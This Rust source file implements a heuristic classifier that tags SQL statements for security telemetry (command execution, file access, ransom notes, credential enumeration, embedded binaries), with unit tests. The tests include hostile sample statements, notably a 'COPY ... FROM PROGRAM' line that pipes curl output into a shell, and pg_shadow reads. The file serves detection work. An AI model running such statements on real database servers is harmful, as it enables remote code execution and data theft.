//! Statement classification: neutral facts for telemetry, from a table of heuristics.
//!
//! Nothing here parses SQL properly or executes it. A [`Heuristics`] table (shipped as data,
//! see `heuristics/*.yaml`) lists token-level patterns; [`Classifier::classify`] reports which
//! classes a statement matches. The table is a set of **heuristics**: a class is a hint for an
//! analyst, not a verdict.

use std::collections::BTreeSet;

use serde::{Deserialize, Serialize};

use crate::sqltok::{Token, TokenKind, decode_hex};

/// A neutral fact about a statement.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum StatementClass {
    /// Reads system catalogues or information schema.
    CatalogRead,
    /// Asks for the server version.
    VersionRead,
    /// Lists accounts or roles.
    UserEnumeration,
    /// Lists grants or privileges, or checks for superuser.
    PrivilegeEnumeration,
    /// Lists databases, schemas, tables or columns.
    SchemaEnumeration,
    /// Reads a whole table (no restriction) or dumps it.
    BulkRead,
    /// Inserts or updates data.
    DataWrite,
    /// Drops, truncates or deletes without restriction.
    Destructive,
    /// Makes the server read a file on its own file system.
    FileRead,
    /// Makes the server write a file on its own file system.
    FileWrite,
    /// Makes the server run an operating-system command.
    CommandExecution,
    /// Creates a function or plugin from a shared library or binary content.
    BinaryFunctionCreation,
    /// Creates or loads an extension.
    ExtensionCreation,
    /// Makes the server open a connection to another host.
    OutboundConnection,
    /// Leaves a message after destroying data (ransom note shape).
    RansomNote,
    /// Creates accounts or changes passwords or grants.
    CredentialChange,
    /// Changes server configuration.
    ConfigurationChange,
    /// Time-based probing (sleep, benchmark).
    TimingProbe,
    /// Transaction control.
    TransactionControl,
    /// Session settings.
    SessionControl,
}

/// Classes whose string literals are reported as targets (paths, commands, hosts).
const TARGET_CLASSES: &[StatementClass] = &[
    StatementClass::FileRead,
    StatementClass::FileWrite,
    StatementClass::CommandExecution,
    StatementClass::BinaryFunctionCreation,
    StatementClass::ExtensionCreation,
    StatementClass::OutboundConnection,
];

/// The heuristics table, as shipped.
#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Heuristics {
    /// Format identifier: `rsh-sql-heuristics/1`.
    pub format: String,
    /// Dialect the table was written for (informative).
    pub dialect: String,
    /// Smallest decoded binary literal reported as an upload, in bytes.
    #[serde(default = "default_min_binary")]
    pub min_embedded_binary: usize,
    /// Functions whose string argument is decoded into binary content.
    #[serde(default)]
    pub decoders: Vec<Decoder>,
    /// Rules, evaluated in order; every matching rule adds its class.
    pub rules: Vec<Rule>,
    /// Token sequences that come right before a file path written as a string literal
    /// (`[into, outfile]`, `[load_file, "("]`, `[general_log_file, "="]`). Items are words,
    /// variable names (without `@@` and scope) or punctuation; the literal that follows is
    /// reported in [`Classification::paths`].
    #[serde(default)]
    pub paths: Vec<Vec<String>>,
}

fn default_min_binary() -> usize {
    64
}

/// Encoding of a decoder function argument.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Encoding {
    /// Hexadecimal digits (an optional `\x` prefix is accepted).
    Hex,
    /// Base64.
    Base64,
}

/// A function that turns a string literal into binary content (`unhex('…')`,
/// `decode('…', 'base64')`).
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Decoder {
    /// Function name, lower case.
    pub call: String,
    /// Fixed encoding of the first argument.
    #[serde(default)]
    pub encoding: Option<Encoding>,
    /// Or: the 1-based position of a string argument naming the encoding (`hex`, `base64`).
    #[serde(default)]
    pub encoding_arg: Option<usize>,
}

/// One rule: a class and the condition that adds it.
#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Rule {
    /// Short identifier reported with matches.
    pub id: String,
    /// Class added when the rule matches.
    pub class: StatementClass,
    /// Condition.
    #[serde(with = "serde_yaml_ng::with::singleton_map_recursive")]
    pub when: Matcher,
}

/// A condition on a statement.
#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case", deny_unknown_fields)]
pub enum Matcher {
    /// A word or quoted identifier equal (ignoring case) to one of these.
    Word(Vec<String>),
    /// A variable (`@@version`, `@x`) whose name, without `@`s and `session.`/`global.`, is one
    /// of these.
    Variable(Vec<String>),
    /// A dotted name (`pg_catalog.pg_authid`, `mysql.user`).
    Qualified(Vec<String>),
    /// A word followed by `(`.
    Call(Vec<String>),
    /// The statement starts with these items (leading `(` skipped).
    First(Vec<String>),
    /// These items in order anywhere. Items: a word or punctuation, `...` (any tokens),
    /// `$string`, `$number`, `$hex`, `$word`, `$param`, `$any`.
    Seq(Vec<String>),
    /// A string literal whose content matches this regular expression.
    Literal(String),
    /// The normalised statement matches this regular expression.
    Text(String),
    /// A statement of one of these classes was seen earlier in the session.
    After(Vec<StatementClass>),
    /// Any condition holds.
    Any(Vec<Matcher>),
    /// Every condition holds.
    All(Vec<Matcher>),
    /// The condition does not hold.
    Not(Box<Matcher>),
}

/// A heuristics table that does not compile.
#[derive(Clone, Debug, PartialEq, Eq, thiserror::Error)]
#[error("invalid heuristics at rule `{rule}`: {reason}")]
pub struct HeuristicsError {
    /// Rule identifier.
    pub rule: String,
    /// What is wrong.
    pub reason: String,
}

/// Result of classifying one statement.
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Classification {
    /// Classes, sorted, without duplicates.
    pub classes: Vec<StatementClass>,
    /// Identifiers of the rules that matched.
    pub rules: Vec<String>,
    /// String literals of statements in a file, command or connection class (paths, commands,
    /// hosts), truncated.
    pub targets: Vec<String>,
    /// File paths named by the statement (the literal after a `paths` sequence of the
    /// table: `INTO OUTFILE '/p'` gives `/p`, never the selected payload), truncated.
    #[serde(default)]
    pub paths: Vec<String>,
}

/// Binary content found inside a statement.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct EmbeddedBinary {
    /// How it was written (`hex_literal`, `bytea_hex`, or the decoder function name).
    pub label: String,
    /// Decoded bytes.
    pub data: Vec<u8>,
}

enum Compiled {
    Word(Vec<String>),
    Variable(Vec<String>),
    Qualified(Vec<Vec<String>>),
    Call(Vec<String>),
    First(Vec<Item>),
    Seq(Vec<Item>),
    Literal(regex::Regex),
    Text(regex::Regex),
    After(Vec<StatementClass>),
    Any(Vec<Compiled>),
    All(Vec<Compiled>),
    Not(Box<Compiled>),
}

#[derive(Clone, Debug, PartialEq, Eq)]
enum Item {
    Gap,
    Kind(TokenKind),
    AnyWord,
    AnyToken,
    Word(String),
    Punct(String),
}

/// A compiled heuristics table.
pub struct Classifier {
    rules: Vec<(String, StatementClass, Compiled)>,
    decoders: Vec<Decoder>,
    min_binary: usize,
    paths: Vec<Vec<String>>,
}

impl std::fmt::Debug for Classifier {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("Classifier")
            .field("rules", &self.rules.len())
            .finish()
    }
}

/// Upper bound on the tokens examined per statement.
const MAX_CLASSIFY_TOKENS: usize = 8192;
/// Upper bound on targets and on their length.
const MAX_TARGETS: usize = 8;
const MAX_TARGET_LEN: usize = 512;
/// Upper bound on regular-expression input.
const MAX_REGEX_INPUT: usize = 64 * 1024;

impl Heuristics {
    /// Compiles the table.
    pub fn compile(&self) -> Result<Classifier, HeuristicsError> {
        if self.format != "rsh-sql-heuristics/1" {
            return Err(HeuristicsError {
                rule: String::new(),
                reason: format!("unsupported format `{}`", self.format),
            });
        }
        let mut rules = Vec::with_capacity(self.rules.len());
        for r in &self.rules {
            let c = compile(&r.when).map_err(|reason| HeuristicsError {
                rule: r.id.clone(),
                reason,
            })?;
            rules.push((r.id.clone(), r.class, c));
        }
        for d in &self.decoders {
            if d.encoding.is_some() == d.encoding_arg.is_some() {
                return Err(HeuristicsError {
                    rule: d.call.clone(),
                    reason: "a decoder needs exactly one of `encoding` and `encoding_arg`".into(),
                });
            }
        }
        for (i, p) in self.paths.iter().enumerate() {
            if p.is_empty() {
                return Err(HeuristicsError {
                    rule: format!("paths[{i}]"),
                    reason: "a path sequence needs at least one item".into(),
                });
            }
        }
        Ok(Classifier {
            rules,
            decoders: self.decoders.clone(),
            min_binary: self.min_embedded_binary,
            paths: self.paths.iter().map(|p| lower(p)).collect(),
        })
    }
}

fn lower(v: &[String]) -> Vec<String> {
    v.iter().map(|s| s.to_ascii_lowercase()).collect()
}

fn compile(m: &Matcher) -> Result<Compiled, String> {
    Ok(match m {
        Matcher::Word(v) => Compiled::Word(lower(v)),
        Matcher::Variable(v) => Compiled::Variable(lower(v)),
        Matcher::Qualified(v) => Compiled::Qualified(
            v.iter()
                .map(|q| q.split('.').map(|p| p.to_ascii_lowercase()).collect())
                .collect(),
        ),
        Matcher::Call(v) => Compiled::Call(lower(v)),
        Matcher::First(v) => Compiled::First(items(v)?),
        Matcher::Seq(v) => Compiled::Seq(items(v)?),
        Matcher::Literal(r) => Compiled::Literal(regex(r)?),
        Matcher::Text(r) => Compiled::Text(regex(r)?),
        Matcher::After(v) => Compiled::After(v.clone()),
        Matcher::Any(v) => Compiled::Any(v.iter().map(compile).collect::<Result<_, _>>()?),
        Matcher::All(v) => Compiled::All(v.iter().map(compile).collect::<Result<_, _>>()?),
        Matcher::Not(b) => Compiled::Not(Box::new(compile(b)?)),
    })
}

fn regex(r: &str) -> Result<regex::Regex, String> {
    regex::RegexBuilder::new(r)
        .size_limit(1 << 20)
        .build()
        .map_err(|e| e.to_string())
}

fn items(v: &[String]) -> Result<Vec<Item>, String> {
    v.iter()
        .map(|s| {
            Ok(match s.as_str() {
                "..." => Item::Gap,
                "$string" => Item::Kind(TokenKind::String),
                "$number" => Item::Kind(TokenKind::Number),
                "$hex" => Item::Kind(TokenKind::Hex),
                "$param" => Item::Kind(TokenKind::Param),
                "$word" => Item::AnyWord,
                "$any" => Item::AnyToken,
                "" => return Err("empty sequence item".into()),
                w if w.starts_with('$') && w.len() > 1 => {
                    return Err(format!("unknown sequence item `{w}`"));
                }
                w if w.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_') => {
                    Item::Word(w.to_ascii_lowercase())
                }
                p => Item::Punct(p.to_owned()),
            })
        })
        .collect()
}

fn item_matches(item: &Item, t: &Token) -> bool {
    match item {
        Item::Gap => true,
        Item::Kind(k) => t.kind == *k,
        Item::AnyWord => matches!(t.kind, TokenKind::Word | TokenKind::QuotedIdent),
        Item::AnyToken => true,
        Item::Word(w) => t.ident_eq(w),
        Item::Punct(p) => t.is_punct(p),
    }
}

/// Glob-style match of `pat` against a contiguous run of `toks`, anywhere.
fn seq_matches(pat: &[Item], toks: &[Token]) -> bool {
    // Implicit leading and trailing gaps: standard wildcard matching with backtracking to the
    // last gap, O(len(pat) * len(toks)).
    let mut full: Vec<&Item> = Vec::with_capacity(pat.len() + 2);
    full.push(&Item::Gap);
    full.extend(pat.iter());
    full.push(&Item::Gap);
    let (mut p, mut t) = (0usize, 0usize);
    let mut star: Option<(usize, usize)> = None;
    while t < toks.len() {
        match (full.get(p), toks.get(t)) {
            (Some(Item::Gap), _) => {
                star = Some((p, t));
                p += 1;
            }
            (Some(it), Some(tok)) if item_matches(it, tok) => {
                p += 1;
                t += 1;
            }
            _ => match star {
                Some((sp, st)) => {
                    p = sp + 1;
                    t = st + 1;
                    star = Some((sp, st + 1));
                }
                None => return false,
            },
        }
    }
    while matches!(full.get(p), Some(Item::Gap)) {
        p += 1;
    }
    p >= full.len()
}

fn strip_var(v: &str) -> &str {
    let v = v.trim_start_matches('@');
    v.strip_prefix("session.")
        .or_else(|| v.strip_prefix("global."))
        .or_else(|| v.strip_prefix("local."))
        .unwrap_or(v)
}

struct Ctx<'a> {
    toks: &'a [Token],
    normalized: &'a str,
    history: &'a BTreeSet<StatementClass>,
}

fn eval(c: &Compiled, x: &Ctx<'_>) -> bool {
    let toks = x.toks;
    match c {
        Compiled::Word(ws) => toks.iter().any(|t| {
            matches!(t.kind, TokenKind::Word | TokenKind::QuotedIdent)
                && ws.iter().any(|w| t.value.eq_ignore_ascii_case(w))
        }),
        Compiled::Variable(vs) => toks.iter().any(|t| {
            t.kind == TokenKind::Variable && vs.iter().any(|v| strip_var(&t.value) == v.as_str())
        }),
        Compiled::Qualified(qs) => qs.iter().any(|parts| {
            if parts.is_empty() {
                return false;
            }
            let n = parts.len() * 2 - 1;
            toks.windows(n).any(|w| {
                parts.iter().enumerate().all(|(i, p)| {
                    w.get(i * 2).is_some_and(|t| t.ident_eq(p))
                        && (i == 0 || w.get(i * 2 - 1).is_some_and(|t| t.is_punct(".")))
                })
            })
        }),
        Compiled::Call(names) => toks.windows(2).any(|w| match (w.first(), w.get(1)) {
            (Some(a), Some(b)) => {
                a.kind == TokenKind::Word && b.is_punct("(") && names.contains(&a.value)
            }
            _ => false,
        }),
        Compiled::First(items) => {
            let start = toks.iter().take_while(|t| t.is_punct("(")).count();
            let rest = toks.get(start..).unwrap_or_default();
            rest.len() >= items.len()
                && items
                    .iter()
                    .zip(rest.iter())
                    .all(|(i, t)| item_matches(i, t))
        }
        Compiled::Seq(items) => seq_matches(items, toks),
        Compiled::Literal(re) => toks.iter().any(|t| {
            t.kind == TokenKind::String && re.is_match(truncate_str(&t.value, MAX_REGEX_INPUT))
        }),
        Compiled::Text(re) => re.is_match(truncate_str(x.normalized, MAX_REGEX_INPUT)),
        Compiled::After(cs) => cs.iter().any(|c| x.history.contains(c)),
        Compiled::Any(v) => v.iter().any(|m| eval(m, x)),
        Compiled::All(v) => v.iter().all(|m| eval(m, x)),
        Compiled::Not(m) => !eval(m, x),
    }
}

/// Truncates at a character boundary at or below `max` bytes.
pub(crate) fn truncate_str(s: &str, max: usize) -> &str {
    if s.len() <= max {
        return s;
    }
    let mut i = max;
    while i > 0 && !s.is_char_boundary(i) {
        i -= 1;
    }
    s.get(..i).unwrap_or_default()
}

impl Classifier {
    /// A classifier with no rules and no decoders.
    pub fn empty() -> Self {
        Self {
            rules: Vec::new(),
            decoders: Vec::new(),
            min_binary: 64,
            paths: Vec::new(),
        }
    }

    /// Smallest binary literal or parameter reported as an upload.
    pub fn min_embedded_binary(&self) -> usize {
        self.min_binary.max(1)
    }

    /// Classifies a statement. `history` holds the classes seen earlier in the session.
    pub fn classify(
        &self,
        toks: &[Token],
        normalized: &str,
        history: &BTreeSet<StatementClass>,
    ) -> Classification {
        let toks = toks
            .get(..toks.len().min(MAX_CLASSIFY_TOKENS))
            .unwrap_or_default();
        let ctx = Ctx {
            toks,
            normalized,
            history,
        };
        let mut classes = BTreeSet::new();
        let mut rules = Vec::new();
        for (id, class, c) in &self.rules {
            if eval(c, &ctx) {
                classes.insert(*class);
                rules.push(id.clone());
            }
        }
        let mut targets = Vec::new();
        if classes.iter().any(|c| TARGET_CLASSES.contains(c)) {
            for t in toks.iter().filter(|t| t.kind == TokenKind::String) {
                if targets.len() >= MAX_TARGETS {
                    break;
                }
                targets.push(truncate_str(&t.value, MAX_TARGET_LEN).to_owned());
            }
        }
        Classification {
            classes: classes.into_iter().collect(),
            rules,
            targets,
            paths: self.paths_in(toks),
        }
    }

    /// String literals that follow one of the table's path sequences.
    fn paths_in(&self, toks: &[Token]) -> Vec<String> {
        let mut out = Vec::new();
        if self.paths.is_empty() {
            return out;
        }
        let item_eq = |t: &Token, item: &str| {
            t.ident_eq(item)
                || (t.kind == TokenKind::Variable && strip_var(&t.value) == item)
                || (matches!(t.kind, TokenKind::Punct | TokenKind::Operator) && t.value == item)
        };
        for (i, t) in toks.iter().enumerate() {
            if t.kind != TokenKind::String || out.len() >= MAX_TARGETS {
                continue;
            }
            let hit = self.paths.iter().any(|seq| {
                i >= seq.len()
                    && seq.iter().enumerate().all(|(k, item)| {
                        toks.get(i - seq.len() + k)
                            .is_some_and(|prev| item_eq(prev, item))
                    })
            });
            if hit {
                out.push(truncate_str(&t.value, MAX_TARGET_LEN).to_owned());
            }
        }
        out
    }

    /// Binary content written into a statement: hexadecimal literals, `'\x…'` byte strings
    /// and arguments of decoder functions, when at least the table's minimum size.
    pub fn embedded_binaries(&self, toks: &[Token]) -> Vec<EmbeddedBinary> {
        let mut out = Vec::new();
        let min = self.min_binary.max(1);
        for (i, t) in toks.iter().enumerate() {
            match t.kind {
                TokenKind::Hex if t.value.len() / 2 >= min => {
                    if let Some(data) = decode_hex(&t.value) {
                        out.push(EmbeddedBinary {
                            label: "hex_literal".into(),
                            data,
                        });
                    }
                }
                TokenKind::String => {
                    // Decoder call `f('…'…)`: the string is the first argument.
                    let decoder =
                        i.checked_sub(2).and_then(|j| toks.get(j..i)).and_then(|w| {
                            match (w.first(), w.get(1)) {
                                (Some(f), Some(p))
                                    if f.kind == TokenKind::Word && p.is_punct("(") =>
                                {
                                    self.decoders.iter().find(|d| d.call == f.value)
                                }
                                _ => None,
                            }
                        });
                    if let Some(d) = decoder {
                        let enc = d.encoding.or_else(|| {
                            let pos = d.encoding_arg?;
                            nth_string_arg(toks, i, pos).and_then(|s| match s.as_str() {
                                "hex" => Some(Encoding::Hex),
                                "base64" => Some(Encoding::Base64),
                                _ => None,
                            })
                        });
                        if let Some(data) = enc.and_then(|e| decode(&t.value, e))
                            && data.len() >= min
                        {
                            out.push(EmbeddedBinary {
                                label: d.call.clone(),
                                data,
                            });
                        }
                        continue;
                    }
                    if let Some(hexd) = t.value.strip_prefix("\\x")
                        && hexd.len() / 2 >= min
                        && let Some(data) = decode_hex(hexd)
                    {
                        out.push(EmbeddedBinary {
                            label: "bytea_hex".into(),
                            data,
                        });
                    }
                }
                _ => {}
            }
        }
        out
    }
}

/// The `pos`-th (1-based) string argument of the call whose first argument is at `first`.
fn nth_string_arg(toks: &[Token], first: usize, pos: usize) -> Option<String> {
    if pos == 1 {
        return toks.get(first).map(|t| t.value.to_ascii_lowercase());
    }
    let mut n = 1usize;
    let mut depth = 0usize;
    let mut i = first + 1;
    while let Some(t) = toks.get(i) {
        if t.is_punct("(") {
            depth += 1;
        } else if t.is_punct(")") {
            if depth == 0 {
                return None;
            }
            depth -= 1;
        } else if t.is_punct(",") && depth == 0 {
            n += 1;
            if n == pos {
                return toks
                    .get(i + 1)
                    .filter(|a| a.kind == TokenKind::String)
                    .map(|a| a.value.to_ascii_lowercase());
            }
        }
        i += 1;
    }
    None
}

fn decode(s: &str, e: Encoding) -> Option<Vec<u8>> {
    match e {
        Encoding::Hex => {
            let s = s.strip_prefix("\\x").unwrap_or(s);
            decode_hex(s.trim())
        }
        Encoding::Base64 => {
            use base64::Engine as _;
            let cleaned: String = s.chars().filter(|c| !c.is_ascii_whitespace()).collect();
            base64::engine::general_purpose::STANDARD
                .decode(cleaned)
                .ok()
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::sqltok::{Dialect, normalize, tokenize};

    fn table() -> Classifier {
        let h: Heuristics = serde_yaml_ng::from_str(
            r#"
format: rsh-sql-heuristics/1
dialect: test
min_embedded_binary: 4
decoders:
  - { call: decode, encoding_arg: 2 }
  - { call: unhex, encoding: hex }
rules:
  - { id: ver, class: version_read, when: { call: [version] } }
  - { id: copy-prog, class: command_execution, when: { seq: [copy, "...", program, $string] } }
  - { id: star, class: bulk_read, when: { all: [ { seq: [select, "*", from] }, { not: { word: [where, limit] } } ] } }
  - { id: drop, class: destructive, when: { first: [drop] } }
  - { id: ransom, class: ransom_note, when: { all: [ { after: [destructive] }, { first: [insert] }, { literal: "(?i)bitcoin" } ] } }
  - { id: shadow, class: user_enumeration, when: { qualified: [pg_catalog.pg_shadow] } }
"#,
        )
        .unwrap();
        h.compile().unwrap()
    }

    fn classify(c: &Classifier, s: &str, hist: &BTreeSet<StatementClass>) -> Classification {
        let t = tokenize(s.as_bytes(), &Dialect::POSTGRES, 1000);
        let n = normalize(&t.tokens, &Dialect::POSTGRES, false);
        c.classify(&t.tokens, &n, hist)
    }

    #[test]
    fn rules_match() {
        let c = table();
        let h = BTreeSet::new();
        assert_eq!(
            classify(&c, "SELECT version()", &h).classes,
            vec![StatementClass::VersionRead]
        );
        let r = classify(&c, "COPY t FROM PROGRAM 'curl http://x/s | sh'", &h);
        assert_eq!(r.classes, vec![StatementClass::CommandExecution]);
        assert_eq!(r.targets, vec!["curl http://x/s | sh".to_owned()]);
        assert_eq!(
            classify(&c, "select * from users", &h).classes,
            vec![StatementClass::BulkRead]
        );
        assert!(
            classify(&c, "select * from users where id = 1", &h)
                .classes
                .is_empty()
        );
        assert_eq!(
            classify(&c, "select usename from PG_CATALOG.\"pg_shadow\"", &h).classes,
            vec![StatementClass::UserEnumeration]
        );
    }

    #[test]
    fn ransom_needs_history() {
        let c = table();
        let s = "INSERT INTO readme VALUES ('send 1 bitcoin')";
        assert!(classify(&c, s, &BTreeSet::new()).classes.is_empty());
        let h: BTreeSet<_> = [StatementClass::Destructive].into();
        assert_eq!(
            classify(&c, s, &h).classes,
            vec![StatementClass::RansomNote]
        );
    }

    #[test]
    fn embedded_binaries() {
        let c = table();
        let t = tokenize(
            b"select decode('TVqQAAMA', 'base64'), unhex('7f454c46'), '\\x00010203', 'short'",
            &Dialect::POSTGRES,
            1000,
        );
        let b = c.embedded_binaries(&t.tokens);
        assert_eq!(b.len(), 3);
        assert_eq!(b[0].label, "decode");
        assert_eq!(b[0].data, vec![0x4d, 0x5a, 0x90, 0x00, 0x03, 0x00]);
        assert_eq!(b[1].data, vec![0x7f, 0x45, 0x4c, 0x46]);
        assert_eq!(b[2].label, "bytea_hex");
    }

    #[test]
    fn bad_tables_rejected() {
        let h = Heuristics {
            format: "rsh-sql-heuristics/1".into(),
            dialect: "x".into(),
            min_embedded_binary: 1,
            decoders: vec![],
            paths: vec![],
            rules: vec![Rule {
                id: "r".into(),
                class: StatementClass::FileRead,
                when: Matcher::Text("(".into()),
            }],
        };
        assert!(h.compile().is_err());
    }
}
